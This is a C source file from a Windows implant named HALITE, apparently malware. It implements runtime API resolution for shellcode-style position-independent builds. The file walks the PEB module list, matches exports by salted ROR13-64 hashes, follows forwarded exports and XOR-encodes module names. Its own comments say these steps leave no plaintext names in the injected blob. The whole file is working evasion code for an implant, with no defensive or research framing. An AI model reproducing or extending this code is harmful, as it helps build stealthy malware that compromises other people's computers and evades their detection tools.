/*
 * pic_api.c - runtime import resolution (see pic_api.h).
 *
 * ONE entry list (src/api_names.def - shared with the build-time hash
 * generator tools/mkhash.c, so the table and the generated constants can
 * never drift) describes every API the implant uses: (module, export name,
 * address of the table slot). Two loaders fill it:
 *
 *   loader_imports()  exe builds: LoadLibraryA + GetProcAddress per entry
 *                     (plaintext names - the exe carries a real import
 *                     table anyway, so there is nothing to hide there).
 *   loader_peb()      PIC builds: walk PEB->Ldr->InMemoryOrderModuleList,
 *                     match exports by hash against each module's export
 *                     directory - salted ROR13-64, constants regenerated
 *                     per build (HALITE_HASH_SALT), no strcmp and no
 *                     plaintext name surface in the blob. Modules the host
 *                     never loaded (iphlpapi, ...) are pulled in with the
 *                     bootstrap-resolved LoadLibraryA.
 */

#include "pic_api.h"

#include <string.h>

implant_api api;

#ifdef HALITE_PIC
/* PIC build: the table carries precomputed hashes only (pic_hash.h). */
typedef struct {
    uint64_t module;  /* PIC_MOD_*: "<mod>.dll", matched case-insensitively */
    uint64_t name;    /* PIC_HASH_*: export name, matched by hash */
    void      **slot; /* &api.<field> */
} api_entry;

#define E(field)            { PIC_MOD_kernel32, PIC_HASH_##field, (void **)&api.field }
#define EM(field, mod)      { PIC_MOD_##mod,    PIC_HASH_##field, (void **)&api.field }
#define EA(field, exp, mod) { PIC_MOD_##mod,    PIC_HASH_##field, (void **)&api.field }
#else
/* Exe build: plaintext names (loader_imports resolves with GetProcAddress). */
typedef struct {
    const char *module; /* base name, matched case-insensitively */
    const char *name;   /* export name, matched exactly */
    void      **slot;   /* &api.<field> */
} api_entry;

#define E(field)            { NULL,        #field, (void **)&api.field }
#define EM(field, mod)      { #mod ".dll", #field, (void **)&api.field }
#define EA(field, exp, mod) { #mod ".dll", exp,    (void **)&api.field }
#endif

/* Expand the shared name list into the table. HALITE_OPTMOD/HALITE_STR are
 * runtime strings for the generated header, not table rows. */
#define HALITE_API(slot)                 E(slot),
#define HALITE_API_MOD(slot, mod)        EM(slot, mod),
#define HALITE_API_ALIAS(slot, exp, mod) EA(slot, exp, mod),
#define HALITE_OPTMOD(str)
#define HALITE_STR(str)

static const api_entry API_ENTRIES[] = {
#include "api_names.def"
    /* Sentinel: the last HALITE_API_MOD line ends in a comma (the OPTMOD/STR
     * hooks expand to nothing), so this absorbs the trailing comma and keeps
     * -Wextra's missing-field-initializers quiet. */
    { 0, 0, NULL }
};

#undef HALITE_API
#undef HALITE_API_MOD
#undef HALITE_API_ALIAS
#undef HALITE_OPTMOD
#undef HALITE_STR

#define API_ENTRY_COUNT (sizeof(API_ENTRIES) / sizeof(API_ENTRIES[0]) - 1)

/* ------------------------------------------------------------------ */
/* loader 1: classic imports (exe builds)                              */
/* ------------------------------------------------------------------ */

#ifndef HALITE_PIC
static int loader_imports(void)
{
    /* Exe builds link the normal mingw import library, so the resolver may
     * call GetModuleHandleA/GetProcAddress/LoadLibraryA directly — no
     * bootstrap problem; the table is what the REST of the code uses. */
    for (size_t i = 0; i < API_ENTRY_COUNT; i++) {
        const api_entry *e = &API_ENTRIES[i];
        const char *mod = e->module ? e->module : "kernel32.dll";
        HMODULE h = GetModuleHandleA(mod);
        if (!h) {
            h = LoadLibraryA(mod);
        }
        if (!h) {
            continue; /* optional module (iphlpapi): slot stays NULL */
        }
        *e->slot = (void *)GetProcAddress(h, e->name);
    }
    return api.Sleep && api.GetTickCount64 && api.LoadLibraryA ? 0 : -1;
}
#endif /* !HALITE_PIC */

/* ------------------------------------------------------------------ */
/* loader 2: PEB walk (PIC builds)                                     */
/* ------------------------------------------------------------------ */

#ifdef HALITE_PIC

#define PIC_MAX_MODULES 160

/* Minimal loader structs (windows.h does not pull in winternl.h, and its
 * LDR_DATA_TABLE_ENTRY variant lacks BaseDllName). Offsets are the stable
 * x64 layout: PEB.Ldr at 0x18, Ldr->InMemoryOrderModuleList at 0x20,
 * LdrDataTableEntry.DllBase at 0x30, BaseDllName at 0x58. */
typedef struct pic_ldr_data {
    BYTE reserved1[8];
    PVOID reserved2[3];
    LIST_ENTRY in_memory_order; /* 0x20 */
} pic_ldr_data;

typedef struct pic_unicode_string {
    USHORT length;
    USHORT maximum_length;
    PWSTR buffer;
} pic_unicode_string;

typedef struct pic_ldr_table {
    LIST_ENTRY in_load_order;   /* 0x00 */
    LIST_ENTRY in_memory_order; /* 0x10 */
    LIST_ENTRY in_init_order;   /* 0x20 */
    PVOID dll_base;             /* 0x30 */
    PVOID entry_point;          /* 0x38 */
    SIZE_T size_of_image;       /* 0x40 */
    pic_unicode_string full_dll_name; /* 0x48 */
    pic_unicode_string base_dll_name; /* 0x58 */
} pic_ldr_table;

typedef struct pic_peb {
    BYTE reserved1[2];
    BYTE being_debugged;
    BYTE reserved2[1];
    PVOID reserved3[2]; /* 0x08..0x17 */
    pic_ldr_data *ldr;  /* 0x18 */
} pic_peb;

typedef struct {
    void    *base;
    char    name[64];
    uint64_t hash; /* pic_hash64_ci(name) */
} pic_module;

static pic_module g_pic_modules[PIC_MAX_MODULES];
static int g_pic_module_count;

/* Wide (ASCII) -> narrow, for BaseDllName comparisons. */
static void pic_w2a(const WCHAR *w, char *out, size_t cap)
{
    size_t o = 0;
    while (o + 1 < cap && w && w[o]) {
        out[o] = (char)(w[o] < 128 ? w[o] : '?');
        o++;
    }
    out[o] = '\0';
}

static void pic_walk_modules(pic_peb *peb)
{
    if (!peb || !peb->ldr) {
        return;
    }
    LIST_ENTRY *head = &peb->ldr->in_memory_order;
    for (LIST_ENTRY *it = head->Flink; it && it != head; it = it->Flink) {
        if (g_pic_module_count >= PIC_MAX_MODULES) {
            break;
        }
        pic_ldr_table *lte = CONTAINING_RECORD(
            it, pic_ldr_table, in_memory_order);
        pic_module *m = &g_pic_modules[g_pic_module_count++];
        m->base = lte->dll_base;
        pic_w2a(lte->base_dll_name.buffer, m->name, sizeof(m->name));
        m->hash = pic_hash64_ci(m->name);
    }
}

static int pic_ci_eq(const char *a, const char *b)
{
    while (*a && *b) {
        char ca = *a, cb = *b;
        if (ca >= 'A' && ca <= 'Z') ca = (char)(ca - 'A' + 'a');
        if (cb >= 'A' && cb <= 'Z') cb = (char)(cb - 'A' + 'a');
        if (ca != cb) return 0;
        a++, b++;
    }
    return *a == *b;
}

static pic_module *pic_find_module(const char *name)
{
    uint64_t want = pic_hash64_ci(name);
    for (int i = 0; i < g_pic_module_count; i++) {
        if (g_pic_modules[i].hash == want &&
            pic_ci_eq(g_pic_modules[i].name, name)) {
            return &g_pic_modules[i];
        }
    }
    return NULL;
}

/* Table/bootstrap lookups carry precomputed PIC_MOD_* constants; a 64-bit
 * collision among the ~160 loaded modules is not a real concern (the string
 * form above still verifies with pic_ci_eq where a runtime string exists). */
static pic_module *pic_find_module_hash(uint64_t want)
{
    for (int i = 0; i < g_pic_module_count; i++) {
        if (g_pic_modules[i].hash == want) {
            return &g_pic_modules[i];
        }
    }
    return NULL;
}

/* Forward-chain depth limit: a crafted/cyclic export table must not
 * spin the resolver forever (each hop is one recursive call). */
#define PIC_EXPORT_MAX_HOPS 8

/* Resolves one export inside one module image by walking its export
 * directory and hash-matching names (salted ROR13-64, no strcmp). Handles
 * name-only lookups; forwarded exports are resolved recursively (bounded
 * by *hops). Returns NULL when absent. */
static void *pic_export_hash_depth(void *base, uint64_t want, int *hops)
{
    if (!base || *hops >= PIC_EXPORT_MAX_HOPS) {
        return NULL;
    }
    (*hops)++;
    PIMAGE_DOS_HEADER dos = (PIMAGE_DOS_HEADER)base;
    if (dos->e_magic != IMAGE_DOS_SIGNATURE) {
        return NULL;
    }
    PIMAGE_NT_HEADERS64 nt =
        (PIMAGE_NT_HEADERS64)((char *)base + dos->e_lfanew);
    if (nt->Signature != IMAGE_NT_SIGNATURE) {
        return NULL;
    }
    IMAGE_DATA_DIRECTORY *exp =
        &nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT];
    if (!exp->VirtualAddress || !exp->Size) {
        return NULL;
    }
    PIMAGE_EXPORT_DIRECTORY ed =
        (PIMAGE_EXPORT_DIRECTORY)((char *)base + exp->VirtualAddress);
    const DWORD *names =
        (const DWORD *)((char *)base + ed->AddressOfNames);
    const WORD *ords =
        (const WORD *)((char *)base + ed->AddressOfNameOrdinals);
    const DWORD *funcs =
        (const DWORD *)((char *)base + ed->AddressOfFunctions);
    for (DWORD i = 0; i < ed->NumberOfNames; i++) {
        const char *en = (const char *)base + names[i];
        if (pic_hash64(en) == want) {
            void *fn = (void *)((char *)base + funcs[ords[i]]);
            /* Forwarded export: the "function" RVA lands inside the export
             * directory as a string naming the real target, e.g.
             * "NTDLL.RtlFoo" or a bare "RtlFoo". The target name is
             * hashed from the runtime string (nothing precomputed). */
            DWORD fn_rva = (DWORD)((char *)fn - (char *)base);
            if (fn_rva >= exp->VirtualAddress &&
                fn_rva < exp->VirtualAddress + exp->Size) {
                const char *fwd = (const char *)fn;
                const char *dot = strchr(fwd, '.');
                if (dot && dot > fwd) {
                    /* Cross-module forward. The token names the module
                     * WITHOUT the ".dll" suffix ("NTDLL"), while the
                     * loaded-module list carries full names
                     * ("ntdll.dll") - append it before the lookup, or
                     * the match can never succeed and the API slot
                     * stays NULL. */
                    char modname[72];
                    size_t mlen = (size_t)(dot - fwd);
                    if (mlen < sizeof(modname) - 4) {
                        memcpy(modname, fwd, mlen);
                        memcpy(modname + mlen, ".dll", 4);
                        modname[mlen + 4] = '\0';
                        pic_module *m = pic_find_module(modname);
                        if (m) {
                            void *target =
                                pic_export_hash_depth(m->base,
                                                      pic_hash64(dot + 1),
                                                      hops);
                            if (target) {
                                return target;
                            }
                        }
                    }
                    /* Module absent (or the target missing there): fall
                     * through to the same-module resolution below. */
                }
                return pic_export_hash_depth(base, pic_hash64(fwd), hops);
            }
            return fn;
        }
    }
    return NULL;
}

static void *pic_export_hash(void *base, uint64_t want)
{
    int hops = 0;
    return pic_export_hash_depth(base, want, &hops);
}

static int loader_peb(void)
{
    pic_peb *peb;
    /* x64 only (PIC builds): the TEB lives at gs:0 and the PEB pointer is at
     * TEB+0x60. (fs:0x30 would be the x86 location; the exe build takes
     * loader_imports() instead and never reads a segment register.) */
    __asm__ volatile("mov %%gs:0x60, %0" : "=r"(peb));
    pic_walk_modules(peb);

    /* Bootstrap pair: kernel32 is always present. */
    pic_module *k32 = pic_find_module_hash(PIC_MOD_kernel32);
    if (!k32) {
        return -1;
    }
    api.GetProcAddress = (FARPROC (*)(HMODULE, LPCSTR))
        pic_export_hash(k32->base, PIC_HASH_GetProcAddress);
    api.LoadLibraryA =
        (HMODULE (*)(LPCSTR))pic_export_hash(k32->base, PIC_HASH_LoadLibraryA);
    if (!api.GetProcAddress || !api.LoadLibraryA) {
        return -1;
    }

    /* Pull in modules the host never loaded (a manual-mapped blob may run
     * in a process that never touched iphlpapi/gdi32). The names are
     * XOR-encoded (api_names.def HALITE_OPTMOD entries) and decoded onto the
     * stack, so the blob carries no plaintext module list either. */
    for (size_t i = 0; i < PIC_OPT_MODULE_COUNT; i++) {
        char mod[PIC_XSTR_MAX_LEN + 1];
        pic_xor_decode(mod, &g_pic_opt_modules[i]);
        if (!pic_find_module(mod)) {
            api.LoadLibraryA(mod);
        }
    }
    g_pic_module_count = 0;
    pic_walk_modules(peb); /* re-walk: LoadLibraryA updated the list */

    for (size_t i = 0; i < API_ENTRY_COUNT; i++) {
        const api_entry *e = &API_ENTRIES[i];
        pic_module *m = pic_find_module_hash(e->module);
        *e->slot = m ? pic_export_hash(m->base, e->name) : NULL;
    }
    return api.Sleep && api.GetTickCount64 && api.LoadLibraryA ? 0 : -1;
}

#endif /* HALITE_PIC */

int api_init(void)
{
#ifdef HALITE_PIC
    return loader_peb();
#else
    return loader_imports();
#endif
}